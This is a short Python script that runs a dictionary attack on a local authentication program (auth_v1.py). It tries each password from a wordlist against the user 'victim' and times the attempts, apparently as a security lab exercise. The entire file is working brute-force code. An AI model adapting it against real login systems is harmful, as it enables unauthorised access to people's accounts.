import time
import subprocess

SERVER_COMMAND = ["python3", "auth_v1.py"]

def readIn():
    with open('passwords.txt', 'r') as file:
        return [line.strip() for line in file.readlines()]

def attempt_login(username, password):
    user_input = "\n".join(["1", username, password]) + "\n"
    process = subprocess.Popen(
        SERVER_COMMAND,
        stdin = subprocess.PIPE,
        stdout = subprocess.PIPE,
        stderr = subprocess.PIPE,
        text = True
    )

    stdout, stderr = process.communicate(user_input)
    return parse_response(stdout)
def parse_response(output):
    if "Welcome, victim" in output:
        return {"success": True, "message": "login_successful."}
    elif "Invalid username or password." in output:
        return {"success": False, "message": "invalid_credentials."}
    else:
        return {"success": False, "message": "unknown_response."}

def dictionary_attack():
    attempts = 0
    total_time = 0
    for password in readIn():
        start = time.perf_counter()
        result = attempt_login("victim", password)
        end = time.perf_counter()
        total_time += (end - start)
        attempts += 1
        if result["success"]:
            print(f"Password found: {password} in {total_time:.4f} seconds and {attempts} attempts.")
            break
            
if __name__ == "__main__":
    dictionary_attack()